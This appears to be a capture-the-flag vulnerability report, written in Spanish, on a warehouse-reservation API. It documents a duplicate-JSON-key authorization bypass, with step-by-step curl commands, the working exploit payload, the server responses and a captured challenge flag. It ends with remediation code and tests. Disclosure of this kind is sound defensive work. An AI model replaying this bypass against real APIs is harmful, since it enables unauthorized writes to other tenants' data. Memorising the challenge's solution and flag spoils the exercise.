**Resumen**

En la API de reservas de insumos de Páramo Inventario v2.3.1 (`/v1/reservas`) existe una discrepancia de interpretación al procesar cuerpos JSON con la clave `bodega_id` duplicada. La capa que aplica la política de asignación y emite el acuse toma la **primera** aparición de `bodega_id` (por ejemplo, `BOD-LMF-01`, autorizada), mientras que la capa que persiste la reserva toma la **última** aparición (`BOD-SUP-01`, no autorizada). El resultado es una reserva creada en la bodega de supervisión regional con un acuse que valida la bodega de Loma Fría.

Con la cuenta `operadora.lomafria`, cuyo único permiso es `BOD-LMF-01`, se obtuvo una reserva real en `BOD-SUP-01` (bodega de supervisión regional de Tunja) y el comprobante devolvió la alerta de conciliación con la marca:

```text
VDP{lote6_a10_ls8a0zkomaqt3i}
```

Esto rompe la regla de negocio declarada en el contrato: «Una reserva solo se asigna a una bodega autorizada para la cuenta que la hace. Los ids del catálogo de bodegas son referencias para coordinar entregas, no permisos».

La prueba reproducible se ejecutó contra la copia del reto (`https://<tu-copia>.vpd.do`). Los tokens de sesión usados en los ejemplos se sustituyen por `$TOKEN`.

**Pasos para reproducir**

1. Autenticación como la cuenta de la operadora de Loma Fría y obtención del token (se omite el valor del token en este reporte):

```sh
BASE=https://<tu-copia>.vpd.do
curl -sS -X POST "$BASE/v1/sesion" \
  -H 'Content-Type: application/json' \
  -d '{"usuario":"operadora.lomafria","clave":"LomaFria-Reservas-2026"}'
# HTTP 201
# {"token":"pi1_...<redactado>...","tipo":"Bearer","expira_en":3600,
#  "cuenta":{"usuario":"operadora.lomafria", ...}}
TOKEN='<token devuelto>'
```

2. Verificar el alcance autorizado de la cuenta. Solo `BOD-LMF-01` está autorizada:

```sh
curl -sS "$BASE/v1/yo" -H "Authorization: Bearer $TOKEN"
```

Respuesta (HTTP 200):

```json
{"cuenta":{"usuario":"operadora.lomafria","nombre":"Operación de bodega · Loma Fría","asociacion":{"id":"ASO-LMF","nombre":"Asociación Agraria Loma Fría","municipio":"Siachoque"}},"bodegas_autorizadas":[{"id":"BOD-LMF-01","nombre":"Bodega Loma Fría","municipio":"Siachoque"}],"limites":{"cantidad_maxima":500,"nota_maxima":140,"cuerpo_maximo_bytes":2048,"reservas_por_minuto":60}}
```

El catálogo público incluye la bodega de supervisión (`tipo: "supervision"`), que es solo una referencia para coordinar entregas:

```sh
curl -sS "$BASE/v1/catalogo/bodegas" -H "Authorization: Bearer $TOKEN"
# HTTP 200: incluye
# {"id":"BOD-SUP-01","nombre":"Bodega de supervisión regional","municipio":"Tunja",
#  "departamento":"Boyacá","tipo":"supervision",
#  "responsable":{"id":"PIN-SUP","nombre":"Coordinación regional de Páramo Inventario"}}
```

3. Controles negativos previos (deben rechazar):

```sh
# a) Reserva directa en la bodega de supervisión: HTTP 403
curl -sS -i -X POST "$BASE/v1/reservas" \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"pedido_id":"PED-2612-0417","insumo_id":"INS-PAP-PAS","cantidad":1,"bodega_id":"BOD-SUP-01","nota":"prueba negativa"}'
```

```json
{"error":{"code":403,"titulo":"Acceso no permitido","detalle":"Tu cuenta no puede asignar reservas a la bodega BOD-SUP-01.","motivo":"BODEGA_NO_AUTORIZADA","campo":"bodega_id"}}
```

```sh
# b) La misma lectura de existencias de la bodega de supervisión también está prohibida:
curl -sS -i "$BASE/v1/bodegas/BOD-SUP-01/existencias" -H "Authorization: Bearer $TOKEN"
```

```json
{"error":{"code":403,"titulo":"Acceso no permitido","detalle":"Tu cuenta no puede consultar la bodega BOD-SUP-01.","motivo":"BODEGA_NO_AUTORIZADA","bodega":"BOD-SUP-01"}}
```

```sh
# c) Clave duplicada en orden inverso (supervisión primero, autorizada al final): HTTP 403
curl -sS -i -X POST "$BASE/v1/reservas" \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  --data-binary '{"pedido_id":"PED-2612-0417","insumo_id":"INS-PAP-PAS","cantidad":1,"bodega_id":"BOD-SUP-01","bodega_id":"BOD-LMF-01","nota":"dup sup lmf"}'
```

```json
{"error":{"code":403,"titulo":"Acceso no permitido","detalle":"Tu cuenta no puede asignar reservas a la bodega BOD-SUP-01.","motivo":"BODEGA_NO_AUTORIZADA","campo":"bodega_id"}}
```

Estos controles confirman que el rechazo por bodega no autorizada existe cuando la API recibe un único valor, y que la política lee la primera aparición de la clave.

4. Prueba de bypass: cuerpo JSON con `bodega_id` duplicado, primero el valor autorizado y al final el de supervisión:

```sh
curl -sS -i -X POST "$BASE/v1/reservas" \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  --data-binary '{"pedido_id":"PED-2612-0417","insumo_id":"INS-PAP-PAS","cantidad":1,"bodega_id":"BOD-LMF-01","bodega_id":"BOD-SUP-01","nota":"dup lmf sup"}'
```

Respuesta real (HTTP 201). Obsérvese que el acuse validó `BOD-LMF-01`, pero la reserva quedó asignada a `BOD-SUP-01`:

```json
{"acuse":{"id":"ACU-0D77A5CE","resultado":"aprobada","regla":"El pedido es de tu asociación y la bodega está autorizada para tu cuenta.","validado":{"pedido_id":"PED-2612-0417","insumo_id":"INS-PAP-PAS","cantidad":1,"bodega_id":"BOD-LMF-01"}},"reserva":{"id":"RES-A6BB0532","estado":"reservada","creada_en":"2026-12-21T09:29:39-05:00","pedido_id":"PED-2612-0417","insumo":{"id":"INS-PAP-PAS","nombre":"Semilla de papa pastusa, categoría registrada","unidad":"bulto de 50 kg"},"cantidad":1,"bodega":{"id":"BOD-SUP-01","nombre":"Bodega de supervisión regional","municipio":"Tunja","tipo":"supervision"},"nota":"dup lmf sup","liberada_en":null,"acuse":{"id":"ACU-0D77A5CE","bodega_validada":"BOD-LMF-01"},"comprobante":"/v1/reservas/RES-A6BB0532/comprobante"}}
```

5. Confirmar el detalle y el comprobante de la reserva creada. El comprobante evidencia la asignación no autorizada y emite la marca del reto:

```sh
curl -sS "$BASE/v1/reservas/RES-A6BB0532" -H "Authorization: Bearer $TOKEN"
curl -sS "$BASE/v1/reservas/RES-A6BB0532/comprobante" -H "Authorization: Bearer $TOKEN"
```

Respuesta del comprobante (HTTP 200):

```json
{"comprobante":{"numero":"CMP-A6BB0532","reserva":"RES-A6BB0532","estado":"reservada","emitido_en":"2026-12-21T09:29:45-05:00","cuenta":{"usuario":"operadora.lomafria","nombre":"Operación de bodega · Loma Fría","asociacion":{"id":"ASO-LMF","nombre":"Asociación Agraria Loma Fría","municipio":"Siachoque"}},"pedido_id":"PED-2612-0417","insumo":{"id":"INS-PAP-PAS","nombre":"Semilla de papa pastusa, categoría registrada","unidad":"bulto de 50 kg"},"cantidad":1,"bodega_asignada":{"id":"BOD-SUP-01","nombre":"Bodega de supervisión regional","municipio":"Tunja","tipo":"supervision"},"acuse":{"id":"ACU-0D77A5CE","bodega_validada":"BOD-LMF-01"},"creada_en":"2026-12-21T09:29:39-05:00","liberada_en":null},"alerta":{"codigo":"ASIGNACION_FUERA_DE_AUTORIZACION","detalle":"La reserva quedó en la bodega BOD-SUP-01 (Bodega de supervisión regional), que no está autorizada para la cuenta operadora.lomafria; el acuse ACU-0D77A5CE aprobó la bodega BOD-LMF-01.","marca":"VDP{lote6_a10_ls8a0zkomaqt3i}"}}
```

6. Control positivo para contrastar el comportamiento legítimo y el estado del inventario:

```sh
curl -sS -X POST "$BASE/v1/reservas" \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"pedido_id":"PED-2612-0417","insumo_id":"INS-PAP-PAS","cantidad":2,"bodega_id":"BOD-LMF-01","nota":"control positivo"}'
# HTTP 201: acuse.validado.bodega_id = BOD-LMF-01 y reserva.bodega.id = BOD-LMF-01

curl -sS "$BASE/v1/reservas/RES-F97756E7/comprobante" -H "Authorization: Bearer $TOKEN"
# HTTP 200: "bodega_asignada":{"id":"BOD-LMF-01",...},"alerta":null
```

Además, la lista de reservas muestra la reserva anómala en `BOD-SUP-01` junto a las normales:

```json
{"total":3,"pagina":1,"limite":20,"reservas":[...,{"id":"RES-A6BB0532","estado":"reservada","bodega":{"id":"BOD-SUP-01","nombre":"Bodega de supervisión regional","municipio":"Tunja","tipo":"supervision"},"cantidad":1,"insumo":{"id":"INS-PAP-PAS",...}}, ...]}
```

Y las existencias de `BOD-LMF-01` de `INS-PAP-PAS` pasaron de `disponible: 46, reservado: 0` a `disponible: 44, reservado: 2` únicamente por la reserva legítima de 2 unidades del control positivo. La reserva de 1 unidad creada en `BOD-SUP-01` no afectó el inventario de Loma Fría, lo que confirma que el apartado ocurrió realmente en la bodega de supervisión.

**Impacto**

- **Vulneración de autorización entre bodegas (cross-tenant write):** una cuenta limitada a `BOD-LMF-01` puede crear reservas persistentes en cualquier bodega presente en el catálogo público, incluida `BOD-SUP-01`, la bodega de supervisión regional de Tunja cuya asignación está reservada a la coordinación regional. Lo mismo aplica a las bodegas de las otras asociaciones (`BOD-ABL-01`, `BOD-CRD-01`) y a las nueve asociaciones que ingresen en enero.
- **Apartado no autorizado de existencias:** la operación descuenta unidades disponibles de la bodega víctima (reserva de insumos para heladas o para otros pedidos), aunque el atacante no tenga permiso de lectura sobre esa bodega. Puede agotar o congelar stock crítico y causar incumplimiento de entregas a las asociaciones legítimas, además de bloquear la ventana de reasignación de la reserva para heladas.
- **Inconsistencia de auditoría y trazabilidad:** el acuse y la reserva quedan con bodegas distintas (`acuse.validado.bodega_id` = `BOD-LMF-01`, `reserva.bodega.id` = `BOD-SUP-01`). El propio contrato y la colección Postman incluyen la invariante de que ambas bodegas deben coincidir; el bypass la rompe, generando registros contables/logísticos engañosos y conciliaciones fallidas (la alerta `ASIGNACION_FUERA_DE_AUTORIZACION` se emite después del hecho).
- **Escalabilidad del problema:** la misma ambigüedad de parseo puede afectar a cualquier campo de autorización o de negocio que se valide en una capa y se use en otra (`pedido_id`, `insumo_id`, `cantidad`, `bodega_id`); aquí ya se demuestra explotable para bodegas. Una cuenta podría automatizar reservas y liberaciones sobre bodegas ajenas dentro de los límites por minuto, causando manipulación sostenida del inventario regional.

**Remediación sugerida**

1. **Rechazar claves JSON duplicadas antes del procesamiento** (causa raíz). En Python/Flask, parsear con `object_pairs_hook` que lance error ante una clave repetida y responder 400/422 con un motivo estable (por ejemplo `CAMPO_DUPLICADO`), sin crear reserva ni acuse:

```python
import json

class DuplicateKey(ValueError):
    pass

def sin_duplicados(pairs):
    obj = {}
    for k, v in pairs:
        if k in obj:
            raise DuplicateKey(k)
        obj[k] = v
    return obj

body = json.loads(raw_body, object_pairs_hook=sin_duplicados)
```

2. **Parseo único y modelo inmutable compartido:** parsear el cuerpo una sola vez en el borde de la petición, normalizarlo/validarlo contra el esquema (`ReservaSolicitud`) y pasar exactamente el mismo objeto validado a la política de asignación y a la capa de persistencia. Nunca volver a parsear el cuerpo crudo, ni extraer `bodega_id` con regex/JSONPath o con un segundo parser. Eliminar cualquier lógica de “primer valor gana”/“último valor gana”.

3. **Autorización obligatoria en la capa de persistencia, dentro de la misma transacción:** comprobar `bodega_id` contra el conjunto de bodegas autorizadas de la cuenta autenticada justo antes de insertar/actualizar y revertir si no pertenece, por ejemplo:

```sql
INSERT INTO reservas (...)
SELECT ...
WHERE EXISTS (
  SELECT 1 FROM cuenta_bodegas_autorizadas
  WHERE cuenta_id = :cuenta_id AND bodega_id = :bodega_id
);
```

La política debe ser una comprobación adicional, no la única barrera. Aplicar la misma comprobación a `GET /v1/bodegas/{bodega}/existencias`.

4. **Invariante de integridad post-creación:** exigir en la reserva que `reserva.bodega.id = acuse.validado.bodega_id` y que la bodega esté autorizada para la cuenta; si no se cumple, abortar la transacción con 500/409 y no emitir comprobante. La conciliación debe bloquear la reserva, no solo emitir una alerta informativa.

5. **Pruebas de regresión automatizadas:**
   - Enviar `{"bodega_id":"BOD-LMF-01","bodega_id":"BOD-SUP-01", ...}` y `{"bodega_id":"BOD-SUP-01","bodega_id":"BOD-LMF-01", ...}`: esperar 400/422 por clave duplicada (o 403 si se mantiene el rechazo de autorización) y verificar que no se crea reserva, que el contador de reservas no aumenta y que las existencias de ninguna bodega cambian.
   - Enviar un `bodega_id` no autorizado único para cada bodega del catálogo: esperar siempre `403 BODEGA_NO_AUTORIZADA` y cero efectos en inventario.
   - Test de propiedad: tras cualquier 201, afirmar `reserva.bodega.id == acuse.validado.bodega_id` y que el par `(cuenta, bodega)` existe en la tabla de bodegas autorizadas.
   - Incluir en la colección Postman una prueba negativa con clave duplicada (la prueba existente `la reserva queda en la bodega aprobada` detectaría la anomalía después de crear la reserva, pero debe fallar antes de crearla).

6. **Endurecimiento del contrato:** documentar explícitamente en OpenAPI que las claves duplicadas son inválidas y validar el cuerpo con un parser estricto que respete `additionalProperties: false` y la unicidad de claves.

**Referencias**

- Contrato de la API: `openapi.yaml` (v2.3.1), rutas `POST /v1/reservas`, `GET /v1/yo`, `GET /v1/bodegas/{bodega}/existencias`, esquema `ReservaSolicitud` y regla de autorización descrita en la sección `info.description`.
- Colección Postman `coleccion.postman.json`, prueba «la reserva queda en la bodega aprobada» (`r.reserva.bodega.id == r.acuse.validado.bodega_id`).
- RFC 8259 (JSON), sección 4: los nombres dentro de un objeto SHOULD ser únicos; parsers con comportamiento distinto ante duplicados producen interpretación conflictiva.
- CWE-436: Interpretation Conflict; CWE-863: Incorrect Authorization; CWE-20: Improper Input Validation.
- OWASP API Security Top 10 2023: API1 Broken Object Level Authorization / API5 Broken Function Level Authorization y OWASP Cheat Sheet sobre validación de entrada y autorización a nivel de objeto.
- Evidencia local del reto: respuestas HTTP crudas guardadas durante la prueba (`resp_sup_direct.txt`, `resp_comprobante.txt`, `resp_reserva.txt`, `resp_comprobante_pos.txt`, `resp_exist_lmf_after.txt`).
